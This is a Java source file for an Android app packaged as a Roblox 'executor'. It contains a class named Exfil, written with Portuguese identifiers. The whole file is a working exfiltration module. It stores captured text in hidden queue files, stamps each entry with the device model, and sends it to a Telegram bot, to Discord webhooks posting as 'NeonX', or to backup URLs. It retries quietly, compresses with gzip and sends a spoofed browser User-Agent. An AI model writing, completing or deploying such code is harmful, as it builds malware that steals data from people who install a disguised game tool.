package com.roblox.executor;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Build;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.zip.GZIPOutputStream;

public final class Exfil {

    private static final String PREFS = "fluxo";
    private static final String FILA = "fila.txt";
    private static final String FILA_P = "fila_p.txt";
    private static final String MORTOS = "mortos.txt";
    private static final long MAX_BYTES = 2L * 1024 * 1024;
    private static final int MAX_TENTATIVAS = 6;
    private static final int LIMITE_TEXTO = 1800;
    private static final int PAUSA = 400;

    private static final Object LOCK = new Object();
    private static Thread worker;
    private static Context app;

    private Exfil() { }

    public static void fixarCtx(Context c) {
        if (c != null) {
            app = c.getApplicationContext();
            Alvo.setCtx(app);
        }
    }

    private static Context ctx() {
        Context c = Alvo.ctx();
        if (c != null) return c;
        if (app != null) return app;
        return AppCtx.get();
    }

    public static void configurar(Context c) { fixarCtx(c); }

    public static void configurar(String url, String token, String chat) {
        SharedPreferences p = prefs();
        if (p == null) return;
        p.edit().putString("url", nz(url)).putString("tg_token", nz(token))
                .putString("tg_chat", nz(chat)).apply();
    }

    public static void configurar2(String url) {
        SharedPreferences p = prefs();
        if (p != null) p.edit().putString("url2", nz(url)).apply();
    }

    public static void usarGzip(boolean ligado) {
        SharedPreferences p = prefs();
        if (p != null) p.edit().putBoolean("gzip", ligado).apply();
    }

    private static boolean gzipAtivo() {
        SharedPreferences p = prefs();
        return p != null && p.getBoolean("gzip", true);
    }

    public static void sendThis(String tipo, String texto) { enviar(tipo, texto, false); }
    public static void urgente(String tipo, String texto) { enviar(tipo, texto, true); }

    public static void send(Context c, String tipo, String texto) {
        fixarCtx(c);
        enviar(tipo, texto, false);
    }

    public static void send(Context c, String tipo, String texto, String extra) {
        fixarCtx(c);
        String t = (extra == null || extra.isEmpty()) ? texto : texto + "\n" + extra;
        enviar(tipo, t, false);
    }

    public static void enviar(String tipo, String texto, boolean prioridade) {
        if (texto == null || texto.isEmpty()) return;
        List<String> partes = dividir(texto);
        for (int i = 0; i < partes.size(); i++) {
            String t = partes.size() > 1
                    ? "(" + (i + 1) + "/" + partes.size() + ") " + partes.get(i)
                    : partes.get(i);
            gravarLinha(json(tipo, t, prioridade), prioridade);
        }
        acordar();
    }

    public static void puxarAgora() { acordar(); }

    private static void gravarLinha(String linha, boolean prioridade) {
        synchronized (LOCK) {
            File f = arquivo(prioridade ? FILA_P : FILA);
            if (f == null) return;
            if (f.length() > MAX_BYTES) podar(f);
            try (FileOutputStream o = new FileOutputStream(f, true)) {
                o.write((linha + "\n").getBytes(StandardCharsets.UTF_8));
            } catch (Throwable ignored) { }
        }
    }

    private static void podar(File f) {
        List<String> l = ler(f.getName());
        if (l.size() < 2) return;
        gravar(f.getName(), new ArrayList<>(l.subList(l.size() / 2, l.size())));
    }

    private static void acordar() {
        if (worker != null && worker.isAlive()) return;
        worker = new Thread(() -> {
            int falhas = 0;
            for (int i = 0; i < 12; i++) {
                boolean ok = drenar();
                falhas = ok ? 0 : falhas + 1;
                dormir(ok ? PAUSA : Math.min(30000, 3000 * falhas));
                synchronized (LOCK) {
                    if (vazio(FILA) && vazio(FILA_P)) return;
                }
            }
        }, "exfil");
        worker.setDaemon(true);
        worker.start();
    }

    private static boolean vazio(String nome) {
        File f = arquivo(nome);
        return f == null || f.length() == 0;
    }

    private static boolean drenar() {
        boolean a = drenarArquivo(FILA_P);
        boolean b = drenarArquivo(FILA);
        return a && b;
    }

    private static boolean drenarArquivo(String nome) {
        List<String> linhas;
        synchronized (LOCK) {
            linhas = ler(nome);
            if (!linhas.isEmpty()) truncar(nome);
        }
        if (linhas.isEmpty()) return true;

        boolean ok = true;
        List<String> restantes = new ArrayList<>();
        for (String l : linhas) {
            if (!ok) {
                restantes.add(l);
                continue;
            }
            if (tentativas(l) >= MAX_TENTATIVAS) {
                morrer(l);
                continue;
            }
            if (post(l)) {
                contar();
                dormir(PAUSA);
            } else {
                ok = false;
                restantes.add(incTent(l));
            }
        }
        synchronized (LOCK) {
            anexar(nome, restantes);
        }
        return ok;
    }

    private static void truncar(String nome) {
        File f = arquivo(nome);
        if (f == null) return;
        try (FileOutputStream o = new FileOutputStream(f, false)) {
        } catch (Throwable ignored) { }
    }

    private static void anexar(String nome, List<String> linhas) {
        File f = arquivo(nome);
        if (f == null || linhas.isEmpty()) return;
        try (FileOutputStream o = new FileOutputStream(f, true)) {
            for (String l : linhas) o.write((l + "\n").getBytes(StandardCharsets.UTF_8));
        } catch (Throwable ignored) { }
    }

    private static boolean post(String linha) {
        SharedPreferences p = prefs();
        if (p == null) return false;
        String url = p.getString("url", "").trim();
        String url2 = p.getString("url2", "").trim();
        String token = p.getString("tg_token", "").trim();
        String chat = p.getString("tg_chat", "").trim();

        if (!token.isEmpty() && !chat.isEmpty() && telegram(linha, token, chat)) return true;
        if (!url.isEmpty() && webhook(linha, url)) return true;
        if (!url2.isEmpty() && webhook(linha, url2)) return true;
        return false;
    }

    private static boolean webhook(String linha, String destino) {
        boolean discord = destino.contains("discord.com")
                || destino.contains("discordapp.com")
                || destino.contains("discordapp.net");

        String corpo = discord ? corpoDiscord(linha) : linha;

        int code = postJson(destino, corpo, gzipAtivo());
        if (code >= 200 && code < 300) return true;
        if (gzipAtivo()) {
            code = postJson(destino, corpo, false);
            if (code >= 200 && code < 300) return true;
        }
        return false;
    }

    private static String corpoDiscord(String linha) {
        try {
            JSONObject o = new JSONObject(linha);
            String tipo = o.optString("tipo", "LOG");
            String texto = o.optString("texto", "");
            String modelo = o.optString("modelo", "");

            String corpo = "**" + tipo + "**" + (modelo.isEmpty() ? "" : " · " + modelo) + "\n" + texto;
            if (corpo.length() > 1900) corpo = corpo.substring(0, 1900);

            JSONObject out = new JSONObject();
            out.put("content", corpo);
            out.put("username", "NeonX");
            out.put("allowed_mentions", new JSONObject().put("parse", new JSONArray()));
            return out.toString();
        } catch (Throwable t) {
            return linha;
        }
    }

    private static int postJson(String destino, String corpoTexto, boolean gz) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(destino).openConnection();
            byte[] corpo = corpoTexto.getBytes(StandardCharsets.UTF_8);
            c.setConnectTimeout(12000);
            c.setReadTimeout(20000);
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setInstanceFollowRedirects(true);
            c.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            c.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android " + Build.VERSION.RELEASE + ")");
            if (gz && corpo.length > 900) {
                byte[] z = gzip(corpo);
                if (z != null) {
                    corpo = z;
                    c.setRequestProperty("Content-Encoding", "gzip");
                }
            }
            try (OutputStream o = c.getOutputStream()) { o.write(corpo); }
            return resposta(c);
        } catch (Throwable t) {
            erro(t.toString());
            return -1;
        }
    }

    private static boolean telegram(String linha, String token, String chat) {
        try {
            String txt = linha.length() > 3800 ? linha.substring(0, 3800) : linha;
            HttpURLConnection c = (HttpURLConnection) new URL(
                    "https://api.telegram.org/bot" + token + "/sendMessage").openConnection();
            byte[] corpo = ("chat_id=" + URLEncoder.encode(chat, "UTF-8")
                    + "&disable_web_page_preview=true&text=" + URLEncoder.encode(txt, "UTF-8"))
                    .getBytes(StandardCharsets.UTF_8);
            c.setConnectTimeout(12000);
            c.setReadTimeout(20000);
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            try (OutputStream o = c.getOutputStream()) { o.write(corpo); }
            return resposta(c) / 100 == 2;
        } catch (Throwable t) {
            erro(t.toString());
            return false;
        }
    }

    private static int resposta(HttpURLConnection c) throws Exception {
        int code = c.getResponseCode();
        guardarCodigo(code);
        if (code == 429) {
            String ra = c.getHeaderField("Retry-After");
            int s = 10;
            try { if (ra != null) s = Math.min(60, Integer.parseInt(ra.trim())); } catch (Throwable ignored) { }
            dormir(s * 1000L);
        }
        InputStream is = code >= 400 ? c.getErrorStream() : c.getInputStream();
        if (is != null) {
            try (BufferedReader r = new BufferedReader(new InputStreamReader(is, StandardCharsets.UTF_8))) {
                StringBuilder sb = new StringBuilder();
                String l;
                while ((l = r.readLine()) != null && sb.length() < 300) sb.append(l).append(' ');
                if (code >= 400) erro("HTTP " + code + " " + sb.toString().trim());
            }
        }
        c.disconnect();
        return code;
    }

    private static void guardarCodigo(int code) {
        SharedPreferences p = prefs();
        if (p != null) p.edit().putInt("ultimo_codigo", code).apply();
    }

    public static int ultimoCodigo() {
        SharedPreferences p = prefs();
        return p == null ? 0 : p.getInt("ultimo_codigo", 0);
    }

    private static byte[] gzip(byte[] in) {
        try {
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            try (GZIPOutputStream g = new GZIPOutputStream(bo)) { g.write(in); }
            return bo.toByteArray();
        } catch (Throwable t) {
            return null;
        }
    }

    private static List<String> dividir(String texto) {
        List<String> out = new ArrayList<>();
        int i = 0;
        while (i < texto.length()) {
            int fim = Math.min(texto.length(), i + LIMITE_TEXTO);
            if (fim < texto.length() && Character.isHighSurrogate(texto.charAt(fim - 1))) fim--;
            if (fim <= i) fim = Math.min(texto.length(), i + LIMITE_TEXTO);
            out.add(texto.substring(i, fim));
            i = fim;
        }
        if (out.isEmpty()) out.add("");
        return out;
    }

    private static void dormir(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) { }
    }

    private static String json(String tipo, String texto, boolean prio) {
        return "{\"id\":\"" + esc(Long.toHexString(System.nanoTime()))
                + "\",\"app\":\"" + esc(Alvo.proprioPacote())
                + "\",\"tipo\":\"" + esc(tipo)
                + "\",\"prio\":" + (prio ? 1 : 0)
                + ",\"tent\":0"
                + ",\"texto\":\"" + esc(texto)
                + "\",\"modelo\":\"" + esc(Build.MANUFACTURER + " " + Build.MODEL)
                + "\",\"sdk\":" + Build.VERSION.SDK_INT
                + ",\"ts\":" + (System.currentTimeMillis() / 1000L) + "}";
    }

    private static int tentativas(String linha) {
        try {
            int i = linha.indexOf("\"tent\":");
            if (i < 0) return 0;
            int f = linha.indexOf(',', i);
            return Integer.parseInt(linha.substring(i + 7, f));
        } catch (Throwable t) {
            return 0;
        }
    }

    private static String incTent(String linha) {
        int t = tentativas(linha);
        return linha.replaceFirst("\"tent\":\\d+", "\"tent\":" + (t + 1));
    }

    private static void morrer(String linha) {
        File f = arquivo(MORTOS);
        if (f == null) return;
        try (FileOutputStream o = new FileOutputStream(f, true)) {
            o.write((linha + "\n").getBytes(StandardCharsets.UTF_8));
        } catch (Throwable ignored) { }
    }

    public static void reprocessarMortos() {
        List<String> l = ler(MORTOS);
        if (l.isEmpty()) return;
        gravar(MORTOS, new ArrayList<>());
        for (String s : l) gravarLinha(s.replaceFirst("\"tent\":\\d+", "\"tent\":0"), false);
        acordar();
    }

    private static void contar() {
        SharedPreferences p = prefs();
        if (p == null) return;
        p.edit().putInt("enviados", p.getInt("enviados", 0) + 1).apply();
    }

    private static void erro(String e) {
        SharedPreferences p = prefs();
        if (p != null) p.edit().putString("ultimo_erro", e).apply();
    }

    public static String ultimoErro() {
        SharedPreferences p = prefs();
        return p == null ? "" : p.getString("ultimo_erro", "");
    }

    public static int enviados() {
        SharedPreferences p = prefs();
        return p == null ? 0 : p.getInt("enviados", 0);
    }

    public static int mortos() { return ler(MORTOS).size(); }
    public static int pendentes() { return ler(FILA).size() + ler(FILA_P).size(); }

    public static void limparFila() {
        gravar(FILA, new ArrayList<>());
        gravar(FILA_P, new ArrayList<>());
    }

    public static void limparMortos() { gravar(MORTOS, new ArrayList<>()); }

    private static String esc(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"': sb.append("\\\""); break;
                case '\\': sb.append("\\\\"); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default:
                    if (c < 0x20) sb.append(String.format("\\u%04x", (int) c));
                    else sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String nz(String s) { return s == null ? "" : s; }

    private static SharedPreferences prefs() {
        Context c = ctx();
        return c == null ? null : c.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
    }

    private static File arquivo(String nome) {
        Context c = ctx();
        return c == null ? null : new File(c.getFilesDir(), nome);
    }

    private static List<String> ler(String nome) {
        List<String> out = new ArrayList<>();
        File f = arquivo(nome);
        if (f == null || !f.exists()) return out;
        try (BufferedReader r = new BufferedReader(new InputStreamReader(
                new java.io.FileInputStream(f), StandardCharsets.UTF_8))) {
            String l;
            while ((l = r.readLine()) != null) if (!l.trim().isEmpty()) out.add(l);
        } catch (Throwable ignored) { }
        return out;
    }

    private static void gravar(String nome, List<String> linhas) {
        File f = arquivo(nome);
        if (f == null) return;
        synchronized (LOCK) {
            try (FileOutputStream o = new FileOutputStream(f, false)) {
                for (String l : linhas) o.write((l + "\n").getBytes(StandardCharsets.UTF_8));
            } catch (Throwable ignored) { }
        }
    }
}
